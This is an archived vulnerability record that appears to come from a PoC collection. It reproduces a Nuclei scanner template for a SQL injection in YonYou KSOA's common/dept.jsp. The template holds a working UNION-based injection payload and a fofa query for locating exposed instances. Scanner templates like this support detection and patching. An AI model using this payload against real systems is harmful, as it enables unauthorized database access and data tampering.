---
title: 'yonyou-ksoa-dept-sqli: YonYou KSOA common/dept.jsp - SQL injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: YonYou KSOA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ksoa-dept-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vMRWJvgk3BSIaOOz24v5Sd8Ep9aBX68lLmpPCXL54_DtMlaLYbqBEZvmOxbD9VVD2jUce-5QUX4_cYdVbdYYGyTMFApBBHHZjcIoFfmGv-2krtab9kqzww
references:
- https://zhuanlan.zhihu.com/p/658151338
- https://blog.csdn.net/weixin_43981050/article/details/133267444
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://mygit.osfipin.com/release/136981534
- https://www.scribd.com/document/750003702/nykaa
---

# yonyou-ksoa-dept-sqli: YonYou KSOA common/dept.jsp - SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vMRWJvgk3BSIaOOz24v5Sd8Ep9aBX68lLmpPCXL54_DtMlaLYbqBEZvmOxbD9VVD2jUce-5QUX4_cYdVbdYYGyTMFApBBHHZjcIoFfmGv-2krtab9kqzww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YonYou KSOA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yonyou KSOA contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: yonyou-ksoa-dept-sqli

info:
  name: YonYou KSOA common/dept.jsp - SQL injection
  author: DhiyaneshDK
  severity: critical
  description: |
    Yonyou KSOA contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://mp.weixin.qq.com/s/I6aG2vFIi5nbVZfuVNpyDw
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="用友-时空KSOA"
  tags: yonyou,oa,sqli,ksoa,vuln

variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/common/dept.jsp?deptid=1'+UNION+ALL+SELECT+60%2Csys.fn_sqlvarbasetostr(HASHBYTES('MD5'%2C'{{num}}'))--+"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '0x{{md5({{num}})}}'

      - type: status
        status:
          - 200
# digest: 490a004630440220408d2169f41702e068d8824769340acb018fdfad105643d98a8e4901c5cf39c5022076d0d2c6fb69d559986c1c68ee2ffe765c9b75ca2562efc9a85efbbf9f054d06:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-ksoa-dept-sqli-yonyou-ksoa-common-dept-jsp-sql-injection.yaml`](../../pocs/2025/2025_yonyou-ksoa-dept-sqli-yonyou-ksoa-common-dept-jsp-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ksoa-dept-sqli.yaml
- https://zhuanlan.zhihu.com/p/658151338
- https://blog.csdn.net/weixin_43981050/article/details/133267444
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://mygit.osfipin.com/release/136981534
- https://www.scribd.com/document/750003702/nykaa
